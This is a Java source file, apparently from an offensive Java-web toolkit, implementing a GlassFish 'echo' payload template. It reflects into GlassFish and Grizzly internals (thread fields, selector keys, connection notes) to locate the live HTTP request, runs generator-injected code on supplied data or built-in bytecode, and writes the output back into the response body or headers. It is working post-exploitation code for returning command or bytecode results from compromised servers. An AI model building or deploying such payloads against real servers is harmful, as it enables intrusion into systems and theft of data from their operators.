package com.reajason.javaweb.probe.payload.response;

import java.io.ByteArrayOutputStream;
import java.io.OutputStream;
import java.io.PrintStream;
import java.io.PrintWriter;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.Set;

/**
 * @author ReaJason
 * @since 2025/8/9
 */
public class GlassFishWriter {

    private static boolean ok = false;

    /**
     * 固定数据（内置字节码等不依赖请求参数的内容）预执行标记与结果：
     * 先执行再找回显位置，回显定位失败也不影响字节码已经执行
     */
    private boolean preRan = false;
    private String preResult = null;

    public GlassFishWriter() {
        if (ok) {
            return;
        }
        boolean written = false;
        try {
            runEarly();
            for (int attempt = 0; attempt < 2 && !written; attempt++) {
                if (writeToCurrentThreadRequest()) {
                    written = true;
                    break;
                }
                if (scanSelectorRequests()) {
                    written = true;
                    break;
                }
                if (attempt == 0) {
                    try {
                        Thread.sleep(10L);
                    } catch (InterruptedException ignored) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
            }
        } catch (Throwable e) {
            e.printStackTrace();
        }
        if (written) {
            ok = true;
        }
    }

    private boolean writeToCurrentThreadRequest() {
        try {
            // GlassFish3
            Object thread = Thread.currentThread();
            Object processorTask = getFieldValue(thread, "processorTask");
            if (processorTask == null) {
                return false;
            }
            Object requestHolder = getFieldValue(processorTask, "request");
            if (requestHolder == null) {
                return false;
            }
            Object request = invokeMethod(requestHolder, "getNote",
                    new Class[]{Integer.TYPE}, new Object[]{Integer.valueOf(1)});
            return tryWriteRes(request);
        } catch (Throwable ignored) {
            return false;
        }
    }

    private boolean scanSelectorRequests() {
        Set<Thread> threads;
        try {
            threads = Thread.getAllStackTraces().keySet();
        } catch (Throwable ignored) {
            return false;
        }
        for (Thread thread : threads) {
            if (thread == null) {
                continue;
            }
            try {
                Object blocker = getThreadBlocker(thread);
                if (blocker == null || !blocker.getClass().getName().contains("Selector")) {
                    continue;
                }
                Object selectorRunner = getFieldValue(blocker, "this$0");
                if (selectorRunner == null) {
                    continue;
                }
                Object keysObject = getFieldValue(selectorRunner, "keys");
                if (!(keysObject instanceof Set)) {
                    continue;
                }
                Set<?> keys = (Set<?>) keysObject;
                Object[] snapshot;
                try {
                    synchronized (keysObject) {
                        snapshot = keys.toArray();
                    }
                } catch (Throwable ignored) {
                    try {
                        snapshot = keys.toArray();
                    } catch (Throwable ignored2) {
                        continue;
                    }
                }
                for (Object key : snapshot) {
                    if (key == null) {
                        continue;
                    }
                    try {
                        Object connection = getFieldValue(key, "attachment");
                        if (connection == null
                                || !connection.getClass().getName().contains("Connection")) {
                            continue;
                        }
                        Object attributes = getFieldValue(connection, "attributes");
                        if (attributes == null) {
                            continue;
                        }
                        Object coyoteRequest = invokeMethod(attributes, "getAttribute",
                                new Class[]{String.class}, new Object[]{"HttpServerFilter.Request"});
                        if (coyoteRequest == null) {
                            continue;
                        }
                        Object requestObject = getFieldValue(coyoteRequest, "request");
                        if (requestObject == null) {
                            continue;
                        }
                        Object notesHolder = getFieldValue(requestObject, "notesHolder");
                        if (notesHolder == null) {
                            continue;
                        }
                        Object request = invokeMethod(notesHolder, "getAttribute",
                                new Class[]{String.class},
                                new Object[]{"org.apache.catalina.connector.Request"});
                        if (request != null && tryWriteRes(request)) {
                            return true;
                        }
                    } catch (Throwable ignored) {
                        // 单个 selector key/空闲连接异常不能中断其余连接的扫描
                    }
                }
            } catch (Throwable ignored) {
                // 单个 selector 线程反射失败不影响其余 selector 线程
            }
        }
        return false;
    }

    private Object getThreadBlocker(Thread thread) {
        try {
            return getFieldValue(thread, "blocker");
        } catch (Throwable ignored) {
            try {
                // JDK 21+
                return getFieldValue(thread, "nioBlocker");
            } catch (Throwable ignored2) {
                return null;
            }
        }
    }

    private boolean isCommitted(Object response) {
        try {
            Object committed = invokeMethod(response, "isCommitted", null, null);
            return Boolean.TRUE.equals(committed);
        } catch (Throwable ignored) {
            return false;
        }
    }

    private boolean tryWriteRes(Object request) throws Exception {
        if (request == null) {
            return false;
        }
        Object response = invokeMethod(request, "getResponse", null, null);
        if (response == null || isCommitted(response)) {
            return false;
        }
        String data = getDataFromReq(request);
        if (data == null || data.isEmpty()) {
            return false;
        }
        String result = preRan ? preResult : execute(data);
        if (result == null) {
            return false;
        }
        if (writeHeader(response, result)) {
            return true;
        }
        if (isCommitted(response)) {
            return false;
        }
        try {
            OutputStream outputStream = (OutputStream) invokeMethod(response, "getOutputStream", null, null);
            if (outputStream != null) {
                outputStream.write(result.getBytes());
                outputStream.flush();
                try {
                    outputStream.close();
                } catch (Throwable ignored) {
                }
                return true;
            }
        } catch (Throwable ignored) {
            // 已获取 Writer 时 getOutputStream 会失败，转而使用 Writer
        }
        try {
            PrintWriter writer = (PrintWriter) invokeMethod(response, "getWriter", null, null);
            if (writer != null) {
                writer.write(result);
                writer.flush();
                try {
                    writer.close();
                } catch (Throwable ignored) {
                }
                return true;
            }
        } catch (Throwable ignored) {
        }
        return false;
    }

    private String getDataFromReq(Object request) throws Exception {
        return null;
    }

    private String run(String data) throws Exception {
        return null;
    }

    /**
     * 固定数据模式（内置字节码等）下 getDataFromReq 已被生成器替换为固定值，不依赖请求对象：
     * 先执行再找回显位置，防止回显定位失败导致字节码根本没执行；
     * 参数触发模式这里拿到 null 或抛异常，落回原有的「先定位再执行」流程
     */
    private void runEarly() {
        String data;
        try {
            data = getDataFromReq(null);
        } catch (Throwable ignored) {
            return;
        }
        if (data == null || data.isEmpty()) {
            return;
        }
        preRan = true;
        preResult = execute(data);
    }

    private String execute(String data) {
        try {
            return run(data);
        } catch (Throwable e) {
            return getErrorMessage(e);
        }
    }

    /**
     * ResponseHeader 通道：由生成器注入，返回 true 表示结果已写进响应头，跳过响应体。
     */
    private boolean writeHeader(Object response, String result) {
        return false;
    }

    @SuppressWarnings("all")
    public static Object invokeMethod(Object obj, String methodName, Class<?>[] paramClazz, Object[] param) throws Exception {
        Class<?> clazz = (obj instanceof Class) ? (Class<?>) obj : obj.getClass();
        Method method = null;
        while (clazz != null && method == null) {
            try {
                if (paramClazz == null) {
                    method = clazz.getDeclaredMethod(methodName);
                } else {
                    method = clazz.getDeclaredMethod(methodName, paramClazz);
                }
            } catch (NoSuchMethodException e) {
                clazz = clazz.getSuperclass();
            }
        }
        if (method == null) {
            throw new NoSuchMethodException(obj.getClass() + " Method not found: " + methodName);
        }
        method.setAccessible(true);
        return method.invoke(obj instanceof Class ? null : obj, param);
    }

    @SuppressWarnings("all")
    public static Object getFieldValue(Object obj, String name) throws Exception {
        Class<?> clazz = obj.getClass();
        while (clazz != Object.class) {
            try {
                Field field = clazz.getDeclaredField(name);
                field.setAccessible(true);
                return field.get(obj);
            } catch (NoSuchFieldException var5) {
                clazz = clazz.getSuperclass();
            }
        }
        throw new NoSuchFieldException(obj.getClass().getName() + " Field not found: " + name);
    }

    @SuppressWarnings("all")
    private String getErrorMessage(Throwable throwable) {
        PrintStream printStream = null;
        try {
            ByteArrayOutputStream outputStream = new ByteArrayOutputStream();
            printStream = new PrintStream(outputStream);
            throwable.printStackTrace(printStream);
            return outputStream.toString();
        } finally {
            if (printStream != null) {
                printStream.close();
            }
        }
    }
}
